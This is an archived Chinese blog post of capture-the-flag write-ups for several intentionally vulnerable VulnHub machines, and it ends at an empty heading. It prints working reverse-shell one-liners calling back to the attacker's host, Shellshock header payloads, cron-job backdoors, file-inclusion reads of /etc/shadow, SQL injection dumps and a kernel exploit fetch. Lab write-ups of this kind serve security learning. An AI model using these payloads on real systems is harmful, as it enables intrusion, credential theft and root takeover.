---
title: vulnhub打靶记录
author: HvAng
blog_name: HvAng's Nests
blog_url: https://hvang10.github.io/
source_url: https://hvang10.github.io/2025/06/06/vulnhub%E6%89%93%E9%9D%B6%E8%AE%B0%E5%BD%95
published_at: '2025-06-05'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Web-learn
summary: 此文诞生于本人实习期间，属于是摸鱼成果，虽然但是也没打几个靶场，毕竟哪有这么爽的鱼可以摸 只能说vulnhub这边的靶场比较偏向教育性质，适合新手，可能进阶的那些我还没接触() 在某次训练营中，被主办方设计的比较贴近实际的仿真靶场给虐到了，后续应该会投向与HTB等靶场平台继续学习了……
  nmap命令参数介绍 待补充 S...
license: 版权归原作者所有
content_hash: sha256:368fd3d8ee8a075fc86fc0f69421d2acf53d24e87b5d60471699742988345aac
---

> **原文标题**：vulnhub打靶记录
> **作者 / 博客**：HvAng（[HvAng's Nests](https://hvang10.github.io/)）
> **原文链接**：<https://hvang10.github.io/2025/06/06/vulnhub%E6%89%93%E9%9D%B6%E8%AE%B0%E5%BD%95>
> **发布日期**：2025-06-05 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

此文诞生于本人实习期间，属于是**摸鱼成果**，虽然但是也没打几个靶场，毕竟哪有这么爽的鱼可以摸

只能说`vulnhub`这边的靶场比较偏向教育性质，适合新手，可能进阶的那些我还没接触()

在某次训练营中，被主办方设计的比较贴近实际的仿真靶场给虐到了，后续应该会投向与**HTB**等靶场平台继续学习了……

# nmap命令参数介绍

待补充

# SickOS1.1

`网络适配器`设置成`NAT模式`
这里靶机需要登陆

![](./images/01.webp)

## 主机发现和端口扫描

`ip a`获取`kali本机`的`ip`，然后扫描该网段的主机存活信息
`nmap -sn 192.168.32.0/24`
靶机上线前后各扫一次就可以找到靶机`ip`了
最小速率`10000`扫描，`-p-`扫描**全部端口**
`nmap --min-rate 10000 -p- 192.168.32.129`

![](./images/02.webp)

发现22端口的`ssh服务`开放，3128端口的`squid-http服务`开放，8080端口的`http服务`关闭
`tcp`再扫一下这三个端口，`-sT`用TCP扫描，`-sV`查看服务版本，`-O`查看操作系统版本，`-p`后面添加端口号

![](./images/03.webp)

`UDP`再扫一次，确保不会漏掉攻击面
`nmap -sU -p22,3128,8080 192.168.32.129`

![](./images/04.webp)

还是没有关键信息

再用`nmap`自带的漏洞扫描脚本扫一下
`nmap --script=vuln -p22,3128,8080 192.168.32.129`
一样没有关键信息

目前得到的信息是，无法访问的8080的端口`web服务`，3128端口的`http代理服务`，22端口的`ssh服务`这边暂时不知道用户名密码也无法入手

也不知道`squid`是个什么玩意，访问对应端口，然后搜`squid/3.1.19`，只知道是一个比较老的开源代理服务器，还涉及到几个`CVE`

## 目录扫描

`dirb http://192.168.32.129 -p http://192.168.32.129:3128`

![](./images/05.webp)

## web渗透

同样需要设置代理才能访问靶机(可以直接搜`proxy`)

![](./images/06.webp)

`robots.txt`告诉我们可以访问一下`/wolfcms`
这是一个`cms内容管理系统`，并且发现文章是**管理员**上传的，找一下`admin`登陆路径

`/wolfcms/?/admin/login`，弱口令`admin/admin`进去了

![](./images/07.webp)

## 反弹shell提权

发现很多`php`代码文件并且可以直接修改，直接塞一句`反弹shell`进去`<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/192.168.32.128/2333 0>&1'"); ?>`
然后保存访问一下，靶机就可以连上我们主机了
`kali`开监听`2333端口`

![](./images/08.webp)

这里拿到的是`mysql`的账密，看一下`/etc/passwd`
发现账户有`root sickos www-data`，并且`root sickos`都有`/bin/bash`的环境，`sickos`可能是一个高权限用户，尝试了`ssh`登陆

发现`sickos/john@123`可以登陆，知道密码我们可以直接提权`sudo su`

## nikto扫描

思路二：

既然涉及到网页服务，也可以拿`nikto`扫一下
`nikto`是一个开源的网页服务器扫描器，坏处就是它不经常更新

这里还是要走一下代理
`nikto -h 192.168.32.129 -useproxy http://192.168.32.129:3128`
发现在`/cgi-bin/status`目录下存在`ShellShock`漏洞

![](./images/09.webp)

`Shellshock`，又称`Bashdoor`，是在`Unix`中广泛使用的`Bash shell`中的一个安全漏洞，首次于2014年9月24日公开。许多互联网守护进程，如网页服务器，使用`bash`来处理某些命令，从而允许攻击者在易受攻击的`Bash`版本上执行任意代码。这可使攻击者在未授权的情况下访问计算机系统

## shellshock漏洞利用

这里可以通过构造恶意的`Referer头`来执行任意命令

`curl -v --proxy http://192.168.32.129:3128 http://192.168.32.129/cgi-bin/status -H "Referer:() { test;}; echo 'Content-Type: text/plain'; echo; echo; /usr/bin/id;exit"`
发现成功执行了

可以`反弹shell`看看有没有可利用的信息

生成`bash反弹shell`命令
`msfvenom -p cmd/unix/reverse_bash lhost=192.168.32.128 lport=2333 -f raw`

`curl -v --proxy http://192.168.32.129:3128 http://192.168.32.129/cgi-bin/status -H "Referer:() { test;}; 0<&113-;exec 113<>/dev/tcp/192.168.32.128/2333;/bin/sh <&113 >&113 2>&113"`

`kali`开监听`nc lvnp 2333`

发现交互很难看，通过`包管理器`看看有没有`Python`之类方便的`交互shell`
`dpkg -l`

`python -c "import pty;pty.spawn('/bin/bash')"`

查看网页的根目录`cd /var/www`
查看权限`ls -al`
发现`connect.py`居然给到了`777`，即**所有用户**都**可读可写可执行**
这里可以根据内容猜测它存在**定时任务**

## 定时任务提权

`cd /etc`
`ls -al | grep "cron"`
`cd cron.d`
`cat automate`
发现它是以`root权限`每分钟执行`connect.py`这个文件，这样就可以通过写`Python的反弹shell命令`到`connect.py`这个文件，就可以成功`root`了

`msfvenom -p cmd/unix/reverse_python lhost=192.168.32.128 lport=2333 -f raw`

然后`kali`开监听，等一分钟左右即可

## 总结

**账密默认配置**可能是个突破口，但现在的环境基本无法利用；**定时任务**也是一个很有用的**提权**思路

# W1R3S1.01

## 主机发现和端口扫描

是一个`ubuntu16`的靶机，同样需要密码登陆

`nmap -sn 192.168.32.0/24`
发现主机`192.168.32.130`
`nmap --min-rate 10000 -p- 192.168.32.130`
发现21端口`ftp文件传输服务`，22端口`ssh服务`，80端口`http服务`，3306端口`mysql服务`

![](./images/10.webp)

发现了`wordpress`登陆网页

`ftp服务`没有什么可以利用的信息，可以通过`get`下载文件

`wordpress`登陆页面的操作都是在跳转`localhost`，不能进行爆密码操作。。。

## 目录扫描

换`dirsearch`扫一下，`kali`的`dirb`没有高亮，不习惯，`python ./dirsearch.py -u 192.168.32.130`

`http://192.168.32.130/administrator/installation/`得知这是一个`Cuppa CMS`，这里的操作页面是没有什么用的，找一下`CMS`的漏洞

## web渗透

`searchsploit cuppa`，告诉我们`/alertConfigField.php`存在**本地/远程文件包含**
获取说明`searchsploit cuppa -m 25971.txt`

这里需要修改一下路径`http://192.168.32.130/administrator/alerts/alertConfigField.php?urlConfig=../../../../../../../../../etc/passwd`

但页面并没有回显，换成`POST请求`或者`curl`
`curl -X POST -d "urlConfig=../../../../../../../../../etc/passwd" http://192.168.32.130/administrator/alerts/alertConfigField.php`
读一下影子文件`/etc/shadow`，因为`passwd`里面的密码只能显示`x`
拿到

```
root:$6$vYcecPCy$JNbK.hr7HU72ifLxmjpIP9kTcx./ak2MM3lBs.Ouiu0mENav72TfQIs8h1jPm2rwRFqd87HDC0pi7gn9t7VgZ0:17554:0:99999:7:::
www-data:$6$8JMxE7l0$yQ16jM..ZsFxpoGue8/0LBUnTas23zaOqg2Da47vmykGTANfutzM8MuFidtb0..Zk.TUKDoDAVRCoXiZAH.Ud1:17560:0:99999:7:::
w1r3s:$6$xe/eyoTx$gttdIYrxrstpJP97hWqttvc5cGzDNyMb0vSuppux4f2CcBv3FwOt2P1GFLjZdNqjwRuP3eUjkgb/io7x9q1iP.:17567:0:99999:7:::
```

这里就拿到了三个用户的密码哈希

## 密码爆破

拿**john**爆一下

![](./images/11.webp)

有密码就直接提权了

## 总结

本靶机找到`cuppa`的漏洞即可，要注意这些不怎么明显的信息

# jarbas

## 主机发现与端口扫描

这是个`centos7`的靶机
`nmap -sn 192.168.32.0/24`
发现主机`192.168.32.131`
`nmap --min-rate 10000 -p- 102.168.32.131`
发现开放了`22 80 3306`
`TCP UDP`扫，`nmap`自带脚本扫，没有得到有用信息

## 目录扫描

`dirb http://192.168.32.131`，诶，没扫到东西出来，指定后缀
`dirb http://192.168.32.131 -X .php,.html`，扫出一个`access.html`

```
tiago:5978a63b4654c73c60fa24f836386d87
trindade:f463f63616cb3f1e81ce46b39f882fd5
eder:9b38e2b1e8b12f426b0d208a7ab6cb98
```

[多行哈希解密](https://hashes.com/en/decrypt/hash)
`italia99 vipsu marianna`

## web渗透

重启了靶机才扫出`8080端口`，我就说登陆界面怎么不见了。。。
账密对不上，得试试排列组合`eder vipsu`
登进去后，随便点击创建项目，居然发现了这个

![](./images/12.webp)

`bash -i >& /dev/tcp/192.168.32.128/2333 0>&1`写入保存然后点击立即构建，本地开监听
`whoami`得知当前用户为`jenkins`，读`/etc/passwd`只有`root ede`r有`/bin/bash`环境，但读取不到`/etc/shadow`
接下来继续找找有没有**定时任务**可以利用

## 定时任务提权

查看系统定时任务`cat /etc/crontab`

![](./images/13.webp)

发现**root权限**运行的定时任务，该`sh脚本`是用来删日志文件的
看一下权限是**777**，那我们直接追加写入`反弹shell`语句就好了
`echo 'bash -i >& /dev/tcp/192.168.32.128/233 0>&1' >> /etc/script/CleaningScript.sh`
`kali`监听`233端口`
这里是**五分钟**执行一次定时任务，等一等就好了

## 总结

还是**定时任务提权**，主要原因是因为该执行脚本权限给的太高了

# primes

哦豁，这是一台用于`OSCP考试`的靶机

## 主机发现与端口扫描

`nmap -sn 192.168.32.0/24`
`nmap --min-rate 10000 -p- 192.168.32.132`
这次只发现了22和80端口
`TCP UDP`自带的`vuln扫描脚本`扫一遍都没发现什么东西，知道了是`wordpress cms`

## 目录扫描

`dirb http://192.168.32.132`
扫出了`/dev` `/wordpress/wp-admin`等一堆路径，依然是需要登陆，但`/dev`告诉了我们要深挖，因此先不要爆破密码了(试了一手弱口令没成功)

继续扫
`dirb http://192.168.32.132 -X .zip,.txt,.php`
`/image.php` `/index.php` `/secret.txt`

`/secret.txt`告诉我们需要在`php`页面上做更多`fuzz`，找到**正确的参数**，还给了工具链接`wfuzz`，`kali`自带有，并且给了下一步的提示`location.txt`

## web渗透

``` wfuzz -c -w /usr/share/wfuzz/wordlist/general/common.txt --hh 136 ``http://192.168.32.132/index.php?FUZZ= ```

得到`file`参数，结合提示访问`/index.php?file=location.txt`
给了`/image.php`页面的参数`secrettier360`

发现能**任意文件读取**而且读不到的**不会返回任何信息**

找到三个有`/bin/bash`环境的用户`root victor guest-w3z5e1`

`shadow`文件读不到
还放了一句`saket:x:1001:1001:find password.txt file in my directory:/home/saket:`

读`/home/saket/password.txt`得到`follow_the_ippsec`
`ssh`试过一遍，不对，那就登陆`wordpress`，发现也不是

再访问`/wordpress`看看，发现博客作者是`victor`，试一下是不是他的密码
`/wordpress/wp-login.php`
成功进入后台

找到一个留给我们的可以执行`php代码`的文件`http://192.168.32.132/wordpress/wp-admin/theme-editor.php?file=secret.php&theme=twentynineteen`

其他位置都**不可写**
写入`shell`

```php
<?php
exec("bash -c 'bash -i >& /dev/tcp/192.168.32.128/2333 0>&1'");
?>
```

保存后需要访问该文件的路径才能建立连接

小查一手
`http://192.168.32.132/wordpress/wp-content/themes/twentynineteen/secret.php`

查看当前权限`sudo -l`

`/home/saket/enc`发现无权限
定时任务这边，在`/root/t.sh`这样就没有办法下手了

## 内核漏洞提权

`uname -a`看到`Linux`版本很低`Linux ubuntu 4.10.0-28-generic #32~16.04.2-Ubuntu`

`searchsploit Linux ubuntu 4.10.0-28`

![](./images/14.webp)

这里有一个**提权漏洞**
`searchsploit -m 45010.c`

查看使用方法，发现需要`gcc编译`，那么我们让靶机`wget`下载下来即可
`kali`开`web服务`，`php -S 0:80`

靶机在`/tmp`目录下(这里有权限)执行，`wget http://192.168.32.128/45010.c`
`gcc`编译，`gcc 45010.c -o getshell`，执行然后提权`./getshell`

`dpkg -l | grep "python"`
`python -c "import pty;pty.spawn('/bin/bash')"`
`cat /root/root.txt`

## OpenSSL解密

思路二：

这里从拿到`www-data`权限开始，`python -c "import pty;pty.spawn('/bin/bash')"` `sudo -l`

```
User www-data may run the following commands on ubuntu:
    (root) NOPASSWD: /home/saket/enc
```

说明当前用户能够以无密码`root`权限运行`enc`，但是还是需要密码，找找看
而且密码这种东西可能存在**备份**，`find / -name "*backup*" 2>dev/null`

`/var/backups`的`passwd.bak` `shadow.bak`没有权限

`cat /opt/backup/server_database/backup_pass`得到`backup_password`

`./enc`告诉我good。。。
但是多了两个东西

```
/bin/cp: cannot stat '/root/enc.txt': Permission denied
/bin/cp: cannot stat '/root/key.txt': Permission denied
```

奥，命令不对
`sudo ./enc`
但是这也让我提前注意到了这两个文件，就在`/home/saket`目录下面

```
nzE+iKr82Kh8BOQg0k/LViTZJup+9DReAsXd/PCtFZP5FHM7WtJ9Nz1NmqMi9G0i7rGIvhK2jRcGnFyWDT9MLoJvY1gZKI2xsUuS3nJ/n3T1Pe//4kKId+B3wfDW/TgqX6Hg/kUj8JO08wGe9JxtOEJ6XJA3cO/cSna9v3YVf/ssHTbXkb+bFgY7WLdHJyvF6lD/wfpY2ZnA1787ajtm+/aWWVMxDOwKuqIT1ZZ0Nw4=
```

```
I know you are the fan of ippsec.

So convert string "ippsec" into md5 hash and use it to gain yourself in your real form.
```

将`ippsec`进行`MD5加密`并以`16进制`输出
`echo -n 'ippsec' | md5sum | awk -F ' ' '{print $1;}' | tr -d '\n' | od -A n -t x1| tr -d '\n' | tr -d ' '`

`openssl -h`，把`enc`的算法写入到`CipherTypeRaw`
`vim CipherTypeRaw`

换行分割解密算法，`awk '{gsub(" ","\n");print}' CipherTypeRaw | sort | uniq > CipherTypes`

解密算法遍历输出，`for cipher in $(cat CipherTypes); do echo "nzE+iKr82Kh8BOQg0k/LViTZJup+9DReAsXd/PCtFZP5FHM7WtJ9Nz1NmqMi9G0i7rGIvhK2jRcGnFyWDT9MLoJvY1gZKI2xsUuS3nJ/n3T1Pe//4kKId+B3wfDW/TgqX6Hg/kUj8JO08wGe9JxtOEJ6XJA3cO/cSna9v3YVf/ssHTbXkb+bFgY7WLdHJyvF6lD/wfpY2ZnA1787ajtm+/aWWVMxDOwKuqIT1ZZ0Nw4=" | openssl enc -d -a -$cipher -K 3336366137346362336339353964653137643631646233303539316333396431 2>/dev/null;echo $cipher;done`

```
Dont worry saket one day we will reach to
our destination very soon. And if you forget
your username then use your old password
==> "tribute_to_ippsec"

Victor,aes-256-ecb
```

得到`saket/tribute_to_ippsec`，`ssh saket@192.168.32.132` `sudo -l`

```
User saket may run the following commands on ubuntu:
    (root) NOPASSWD: /home/victor/undefeated_victor
```

`sudo /bin/bash`得到
`Sorry, user saket is not allowed to execute '/bin/bash' as root on ubuntu.`

尝试`sudo /home/victor/undefeated_victor`，得到`if you can defeat me then challenge me in front of you /home/victor/undefeated_victor: 2: /home/victor/undefeated_victor: /tmp/challenge: not found`

给`/tmp/challenge`赋予`/bin/bash`的可执行环境，即可`root`权限执行，成功`root`

```
echo '#!/bin/bash' > /tmp/challenge
echo '/bin/bash' >> /tmp/challenge
chmod +x /tmp/challenge
sudo /home/victor/undefeated_victor
cat /root/root.txt
```

## 总结

感觉低版本内核漏洞还是太少见了，不过`OpenSSL`解密也是一种新奇的思路

# LAMPSecurity: CTF4

## 主机发现与端口扫描

`192.168.32.133`

```
PORT    STATE  SERVICE
22/tcp  open   ssh
25/tcp  open   smtp
80/tcp  open   http
631/tcp closed ipp
```

`TCP UDP`扫都没什么东西
`nmap`自带漏洞脚本，扫出了`CSRF、SQL`注入漏洞

## web渗透

看了一些登陆页面和`/robots.txt`的路径，小爆了账密一下，没有用，`/mail`，`SquirreMail1.4.17`，存在**远程代码执行漏洞**，但找不到有用的相关参考，然后博客文章，试了一下，发现用的是`mysql`
`http://192.168.32.133/index.html?page=blog&title=Blog&id=5`

`sqlmap`直接**爆数据库**
`sqlmap -u 'http://192.168.32.133/index.html?page=blog&title=Blog&id=5' --dbs --dump --batch`

```
Database: ehks
Table: user
[6 entries]
+---------+-----------+--------------------------------------------------+
| user_id | user_name | user_pass                                        |
+---------+-----------+--------------------------------------------------+
| 1       | dstevens  | 02e823a15a392b5aa4ff4ccb9060fa68 (ilike2surf)    |
| 2       | achen     | b46265f1e7faa3beab09db5c28739380 (seventysixers) |
| 3       | pmoore    | 8f4743c04ed8e5f39166a81f26319bb5 (Homesite)      |
| 4       | jdurbin   | 7c7bc9f465d86b8164686ebb5151a717 (Sue1978)       |
| 5       | sorzek    | 64d1f88b9b276aece4b0edcc25b7a434 (pacman)        |
| 6       | ghighland | 9f3eb3087298ff21843cc4e013cf355f (undone1)       |
+---------+-----------+--------------------------------------------------+
```

尝试`ssh`登陆，`Kali`这边有问题，`windows`这边成功了
`ssh -oKexAlgorithms=diffie-hellman-group-exchange-sha1,diffie-hellman-group14-sha1,diffie-hellman-group1-sha1 -oHostKeyAlgorithms=ssh-rsa,ssh-dss dstevens@192.168.32.133 -o macs=hmac-sha1-96`

有密码，`sudo su`或者`sudo /bin/bash`，新启动一个新的`bash`线程命令，成功`root`，后续发现只有数据库里面的前两个用户可以`root`

## 总结

成脚本小子了()

# LAMPSecurity: CTF5

## 主机发现与端口扫描

`192.168.32.134`

```
PORT      STATE SERVICE
22/tcp    open  ssh
25/tcp    open  smtp
80/tcp    open  http
110/tcp   open  pop3
111/tcp   open  rpcbind
139/tcp   open  netbios-ssn
143/tcp   open  imap
445/tcp   open  microsoft-ds
901/tcp   open  samba-swat
3306/tcp  open  mysql
54651/tcp open  unknown
```

用`nmap`自带的漏洞脚本扫一下，嘶，跟上个靶机的情况一样

## web渗透

访问`web服务`，发现`Blo`g登陆里面的`NanoCM`S，小爆一手`admin`，没有
既然是`cms`，那找找洞`searchsploit nanocms`

`NanoCMS v0.4 - Remote Code Execution (RCE) (Authenticated)`
远程代码执行，但需要登陆认证

继续搜索(`nanocms exploit`，搜漏洞的话，全是这个靶场的`wp`)，找到了`NanoCMS '/data/pagesdata.txt' Password Hash Information Disclosure Vulnerability`

`s:8:"username";s:5:"admin";s:8:"password";s:32:"9d2f75377ac0ab991d40c91fd27e52fd";`
[somd5](https://www.somd5.com/)查一手，得到`shannon`

## 提权

随便找个可以编辑代码的地方，插进去(因为这里就是个`php`文件)
`<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/192.168.32.128/2333 0>&1'"); ?>`
然后访问

`cat /etc/passwd`，看见了很多有`/bin/bash`环境的用户，但没有密码，也看不了`shadow`文件

注意隐藏目录`ls -al`，`/home`目录下，`patrick`目录发现了tomboy桌面笔记软件，看看历史`.tomboy.log`
`12/5/2012 7:25:03 AM [DEBUG]: Saving 'Root password'...`

或者直接搜`pass字符串`(这也是个找关键字符串的好东西啊)，`grep -R -i pass /home/* 2>/dev/null`

`cat /home/patrick/.tomboy/481bca0d-7206-45dd-a459-a72ea1131329.note`
得到`50$cent`
可交互`shell`，`python -c 'import pty; pty.spawn("/bin/bash")'`
切换`root`用户，`su root`

## 总结

多翻翻用户的日志？看用户整了点什么操作

# LAMPSecurity: CTF7

## 主机发现与端口扫描

emmm，重启了好几次都扫不到，[参考修改配置文件](https://blog.csdn.net/sinat_35845281/article/details/126067936)

后面才发现原来打开靶机的时候要选择`我已移动该虚拟机`

`192.168.32.135`

```
PORT      STATE  SERVICE
22/tcp    open   ssh
80/tcp    open   http
137/tcp   closed netbios-ns
138/tcp   closed netbios-dgm
139/tcp   open   netbios-ssn
901/tcp   open   samba-swat
5900/tcp  closed vnc
8080/tcp  open   http-proxy
10000/tcp open   snet-sensor-mgmt
```

都扫了一遍，没什么东西

## web渗透

**80端口**这边，貌似只有注册用户，连登陆界面都没有看见，**SQL注入**也试了一下，不行

**8080端口**上来就是登陆，然后抓包想爆一下，发现了这东西

![](./images/15.webp)

`<!--select * from users where username='admin' AND password=md5('admin123') and is_admin=1-->`
这里就很舒服了，直接**单引号闭合**，**万能密码登陆**，`' or 1=1 #`，密码随便

`http://192.168.32.135:8080/readings.php`，找个编辑框写入**反弹shell**，`<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/192.168.32.128/2333 0>&1'"); ?>`

`There was a problem uploading to /var/www/html/assets/`
发现他们下载的文件都在`/var/www/html/assets/`，但我们代码是无法被执行的

并且这个目录下的内容是可访问的，我们可以直接把**反弹shell**语句写入到文件，然后上传（其他两个位置是无法上传文件的）

`http://192.168.32.135/assets/`访问该文件即可

## 提权

`python -c "import pty;pty.spawn('/bin/bash')"`获取**交互shell**

`sudo -l` 查看权限，没密码
`cat /etc/passwd`
`cat /etc/shadow`，没权限

回到`web目录`，回退，`/var/www/admin`，然后在`/var/www/admin/inc/db.php`发现**数据库密码为空**
`mysql -u root -p`
直接就登进来了

```sql
show databases;
use website;
show tables;
select * from users;
```

复制账号密码，然后保存利用命令行导出密码哈希
`cat up | awk -F ' ' {'print $4'} > password.txt`

先解压**rockyou字典**，`sudo gzip -d /usr/share/wordlists/rockyou.txt.gz`

`hashcat -a 0 -m 0 password.txt /usr/share/wordlists/rockyou.txt`
以前想用`hashcat`爆，发现都是没内存？然后这次[参考](https://www.cnblogs.com/micr067/p/16494384.html)修改，换成单核(1*4，之前2*2)，内存拉到4g(以前2g)

把爆破结果复制保存，然后继续分割
`cat pass.txt | awk -F ':' {'print $2'} > password`
用户名也搞一手
`cat up | awk -F ' ' {'print $2'} | awk -F '@' {'print $1'} > username`

## 密码喷射脚本登陆ssh

`apt-get install crackmapexec`

`crackmapexec ssh 192.168.32.135 -u username -p password --continue-on-success`

```
brian:my2cents
alice:turtles77
leon:qwer1234
julia:madrid
michael:somepassword
charles:chuck33
```

`ssh -oKexAlgorithms=diffie-hellman-group-exchange-sha1,diffie-hellman-group14-sha1,diffie-hellman-group1-sha1 -oHostKeyAlgorithms=ssh-rsa,ssh-dss brian@192.168.32.135 -o macs=hmac-sha1-96`

有密码直接root就好了

## 总结

- 数据库中肯定会记录一些关键信息，看看有没有办法获取
- 批量ssh登陆，`crackmapexec`是个好东西

# pWnOS2.0

## 主机发现与端口扫描

需要先将`vmware`的子网设成`10.10.10.0`
`nmap -sn 10.10.10.0/24`
这个靶机**固定ip**为`10.10.10.100`

只扫出了`22、80`端口，`vuln脚本`扫描可以发现是一个**博客系统**

## 目录扫描

没什么关键信息，从`/blog`入手

## web渗透

开始一顿乱点，**万能密码**还能登陆，但没鸟用

但这里还可以**sql注入**，抓登陆包保存，然后

```
sqlmap -r packet.txt --dbs
sqlmap -r packet.txt -D ch16 --tables
sqlmap -r packet.txt -D ch16 -T users --columns
sqlmap -r packet.txt -D ch16 -T users -C first_name,last_name,pass --dump
```

可惜`kali`这边没爆出来但是拿到了密码哈希，可以在线网站解，但后面发现根本没用

`/blog/rss.php`，发现`SPHPBLOG 0.4.0`，`index.ph`p显示的是`Simple PHP Blog 0.4.0`，那就是一个**博客cms**喽，也可以用`whatweb`识别一下`whatweb http://10.10.10.100/blog/`

`searchsploit Simple PHP Blog 0.4.0`
`searchsploit Simple PHP Blog 0.4.0 -m 1191.pl`
`perl`脚本，安装依赖`apt install libswitch-perl`

`perl 1191.pl`看看怎么个用法
`perl 1191.pl -h http://10.10.10.100/blog -e 3 -U HvAng -P HvAng`
1和2都没利用到，2的哈希一看就是**加盐**了，破解不了

登陆后，`new blog`可写入**shell语句**但貌似无法访问

找到一个上传图像的页面`/blog/upload_img.php`，`<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/10.10.10.128/2333 0>&1'");?>`
上传`shell.php`之后拿不到路径，那就大胆猜测一手`/blog/images`

发现上面`1`的`cmd.php`也在这`http://10.10.10.100/blog/images/cmd.php?cmd=`，不过还是终端好用

## 提权

`dpkg -l | grep python`
`python -c "import pty;pty.spawn('/bin/bash')"`
翻了一下`/etc/passwd` `/etc/shadow` `/etc/crontab`，找到了用户`Dan`有`/bin/bash`环境，然后继续找找数据库，找到**数据库配置文件**
`cat /var/www/mysqli_connect.php`
`mysql -u root -p`，密码`goodday`，居然不对
再找一下，`find / -name 'mysqli_connect.php' 2>/dev/null`，得到`/var/mysqli_connect.php`
密码为`root@ISIntS`

```sql
show databases;
use ch16;
show tables;
select * from users;
```

得到`Dan`的**密码哈希**`c2c4b4e51d9e23c02c15702c136c3e950ba9a4af`，在线网站得到`killerbeesareflying`
丢，密码不对
尝试直接`root`，`ssh root@10.10.10.100`，密码`root@ISIntS`，阿西吧

## 总结

还是要注意**数据库敏感信息**

# pWnOS1.0

## 主机发现与端口扫描

现在学聪明了，都选择**我已移动虚拟机**
`192.168.32.128`，我的`kali`到129了

```
PORT      STATE SERVICE
22/tcp    open  ssh
80/tcp    open  http
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
10000/tcp open  snet-sensor-mgmt
```

好像没什么信息了

## web渗透

对参数进行修改，触发报错
`http://192.168.32.128/index1.php?help=true&connect=`，`Warning: include()`可知此处可以进行文件包含

```
root:x:0:0:root:/root:/bin/bash
...
vmware:x:1000:1000:vmware,,,:/home/vmware:/bin/bash
obama:x:1001:1001::/home/obama:/bin/bash
osama:x:1002:1002::/home/osama:/bin/bash
yomama:x:1003:1003::/home/yomama:/bin/bash
```

访问扫描的目录，`http://192.168.32.128/php/phpMyAdmin/`
发现`phpMyAdmin 2.6.3-pl1`，没密码，先放一边

那就只有**10000端口**可以访问了，是`webmin`的登陆界面，找默认账密，登不上去

`searchsploit webmin`

```
Webmin < 1.290 / Usermin < 1.220 - Arbitrary File Disclosure                      | multiple/remote/1997.php
Webmin < 1.290 / Usermin < 1.220 - Arbitrary File Disclosure                      | multiple/remote/2017.pl
```

有**任意文件读取**漏洞，正好我们读不到`shadow`文件，我们可以试试看
`searchsploit webmin -m 2017.pl`
`perl 2017.pl -h`
`perl 2017.pl 192.168.32.128 10000 /etc/shadow 0`

```
vmware:$1$7nwi9F/D$AkdCcO2UfsCOM0IC8BYBb/:14042:0:99999:7:::
obama:$1$hvDHcCfx$pj78hUduionhij9q9JrtA0:14041:0:99999:7:::
osama:$1$Kqiv9qBp$eJg2uGCrOHoXGq0h5ehwe.:14041:0:99999:7:::
yomama:$1$tI4FJ.kP$wgDmweY9SAzJZYqW76oDA.:14041:0:99999:7:::
```

上面内容保存为`hash`文件
`john hash --wordlist=/usr/share/wordlists/rockyou.txt`

得到`vmware/h4ckm3`

`ssh -oKexAlgorithms=diffie-hellman-group-exchange-sha1,diffie-hellman-group14-sha1,diffie-hellman-group1-sha1 -oHostKeyAlgorithms=ssh-rsa,ssh-dss vmware@192.168.32.128 -o macs=hmac-sha1-96`

## 提权

这台机子跑不了`sudo`，看了下定时任务，貌似没思路

然后，前面读取的`shadow`文件，肯定是以**root**的权限读取的，那么我们通过靶机执行我们的`反弹shell`脚本就可以**root**了

`cp /usr/share/webshells/perl/perl-reverse-shell.pl shell.cgi`并且`vim`修改`ip`和端口

`kali`开启`web`服务`php -S 0:80`
靶机下载`wget http://192.168.32.129/shell.cgi`，并添加**执行权限**，`chmod +x shell.cgi`

`perl 2017.pl 192.168.32.128 10000 /home/vmware/shell.cgi 0`
`kali`开启监听

这里必须使用`cgi`后缀的原因貌似是，靶机的作者对`apache`中间件做了**解析后缀**的限制，但是没有限制`cgi`文件，其他的`php`、`pl`文件都无法执行

## 思路二

还是根据上面的**任意文件读取**漏洞来的，因为我们可能未必能读到`shadow`文件，**权限不够**

### ssh敏感文件Authorized_keys获取

根据参考文章：`OpenSSL 0.9.8e`这个版本的`OpenSSL`可以**根据公钥找到私钥**，实现**免密登陆**（可是你没登陆靶机怎么知道哪个版本呢？）

`perl 2017.pl 192.168.32.128 10000 /home/vmware/.ssh/authorized_keys 0`

```
ssh-rsa AAAAB3NzaC1yc2EAAAABIwAAAQEAzASM/LKs+FLB7zfmy14qQJUrsQsEOo9FNkoilHAgvQuiE5Wy9DwYVfLrkkcDB2uubtMzGw9hl3smD/OwUyXc/lNED7MNLS8JvehZbMJv1GkkMHvv1Vfcs6FVnBIfPBz0OqFrEGf+a4JEc/eF2R6nIJDIgnjBVeNcQaIM3NOr1rYPzgDwAH/yWoKfzNv5zeMUkMZ7OVC54AovoSujQC/VRdKzGRhhLQmyFVMH9v19UrLgJB6otLcr3d8/uAB2ypTw+LmuIPe9zqrMwxskdfY4Sth2rl6D3bq6Fwca+pYh++phOyKeDPYkBi3hx6R3b3ETZlNCLJjG7+t7kwFdF02Iuw== vmware@ubuntuvm
```

这个版本的`OpenSSH`用了伪随机数获取密钥，我们可以用伪随机数生成器`PRG`(pseudo random number generator)进行私钥的破解

```
searchsploit prng
searchsploit prng -m 5622.txt
cat 5622.txt
wget https://gitlab.com/exploit-database/exploitdb-bin-sploits/-/raw/main/bin-sploits/5622.tar.bz2
tar -jxvf 5622.tar.bz2
grep -lr 'AAAAB3NzaC1yc2EAAAABIwAAAQEAzASM/LKs+FLB7zfmy14qQJUrsQsEOo9FNkoilHAgvQ'
cp rsa/2048/d8629ce6dc8f2492e1454c13f46adb26-4566 private_key
```

`ssh -i private_key -oKexAlgorithms=diffie-hellman-group-exchange-sha1,diffie-hellman-group14-sha1,diffie-hellman-group1-sha1 -oHostKeyAlgorithms=ssh-rsa,ssh-dss -oPubkeyAcceptedKeyTypes=ssh-rsa,ssh-dss vmware@192.168.32.128 -o macs=hmac-sha1-96`

难绷，`windows`这边也登不上去了，还是需要密码，`kali`直接`command-line line 0: Bad key types 'ssh-rsa,ssh-dss'.`，不会整了，蒜鸟蒜鸟

所以，这一步正常的话是可以通过私钥文件，免密登陆的

### shellshock漏洞提权

